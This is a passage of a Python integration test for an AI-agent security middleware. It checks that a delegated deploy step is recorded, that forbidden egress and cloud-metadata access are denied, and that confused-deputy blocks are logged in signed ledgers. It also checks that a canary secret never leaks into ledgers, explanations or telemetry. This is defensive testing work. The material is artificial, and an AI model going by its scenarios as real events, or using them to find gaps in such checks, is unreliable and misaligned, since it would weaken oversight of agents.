        # Scenario 5: LangGraph delegation into secops-deployer (KestMiddleware) + 5-surface witness check
        now[0] += 1
        s5_out = await triage.run_turn(
            clean_sess,
            f"Delegate deploy note for {incident.incident_id}.",
            deployer=deployer,
        )
        s5_tools = {
            str(m.name): m for m in s5_out["messages"] if isinstance(m, ToolMessage) and m.name
        }
        assert '"recorded": true' in str(s5_tools["delegate_deploy_note"].content)
        assert env.pagerduty.incident_notes == [{"inc": "INC-900", "note": "deployed"}]

        deny_status, deny_json = await deployer.handle_http_request("POST", "/forbidden-egress")
        assert deny_status == 403
        assert deny_json["error"] == "CAPABILITY_UNAVAILABLE"
        assert deny_json["denial_code"] == DenialCode.MANIFEST_CEILING_EXCEEDED.value
        _assert_deny_span(DenialCode.MANIFEST_CEILING_EXCEEDED)
        assert env.http_transport.metadata_hits == 0
    finally:
        await triage.aclose()
        await deployer.aclose()

    _, triage_recs = verify_sqlite_ledger(
        triage_db, trust_json, forbidden_substrings=(emu_mod.CANARY_SECRET,)
    )
    assert any(r["denial_code"] == "CONFUSED_DEPUTY_BLOCK" for r in triage_recs)
    assert any(r["denial_code"] == "TOOL_UNCLASSIFIED" for r in triage_recs)

    con_tri = sqlite3.connect(str(triage_db))
    try:
        triage_jws = [
            str(r[0])
            for r in con_tri.execute(
                "SELECT jws_compact FROM ledger_entries ORDER BY session_id, seq"
            ).fetchall()
        ]
    finally:
        con_tri.close()

    verify_sqlite_ledger(deployer_db, trust_json, witness_entries_list=[triage_jws])

    tb_path = keys_dir / "trust_bundle.json"
    for primary_db, peer_db in ((deployer_db, triage_db), (triage_db, deployer_db)):
        report, exit_code = verify_ledger_files(
            ledger_path=primary_db,
            trust_bundle_path=tb_path,
            witness_paths=[peer_db],
        )
        assert exit_code == 0
        assert report["merkle_verified"] is True
        assert all(w["verified"] is True for w in report["witness_checks"])

    explain_out, exp_code = explain_session(
        ledger_path=triage_db,
        session_id="sess-ops-08-deputy",
        trust_bundle_path=tb_path,
    )
    assert exp_code == 0
    assert explain_out["causal_summary"]["denial_code"] == "CONFUSED_DEPUTY_BLOCK"
    assert explain_out["causal_summary"]["first_untrusted_entry_id"] is not None
    assert emu_mod.CANARY_SECRET not in json.dumps(explain_out)

    assert telemetry_capture.spans
    for sp in telemetry_capture.spans:
        sp_attrs = dict(sp.attributes or {})
        for key in MANDATORY_SPAN_ATTRIBUTES:
            assert key in sp_attrs
        assert emu_mod.CANARY_SECRET not in json.dumps(sp_attrs, default=str)
        for ev in getattr(sp, "events", ()) or ():
            assert emu_mod.CANARY_SECRET not in str(getattr(ev, "name", ""))
            ev_attrs = dict(getattr(ev, "attributes", None) or {})
            assert emu_mod.CANARY_SECRET not in json.dumps(ev_attrs, default=str)
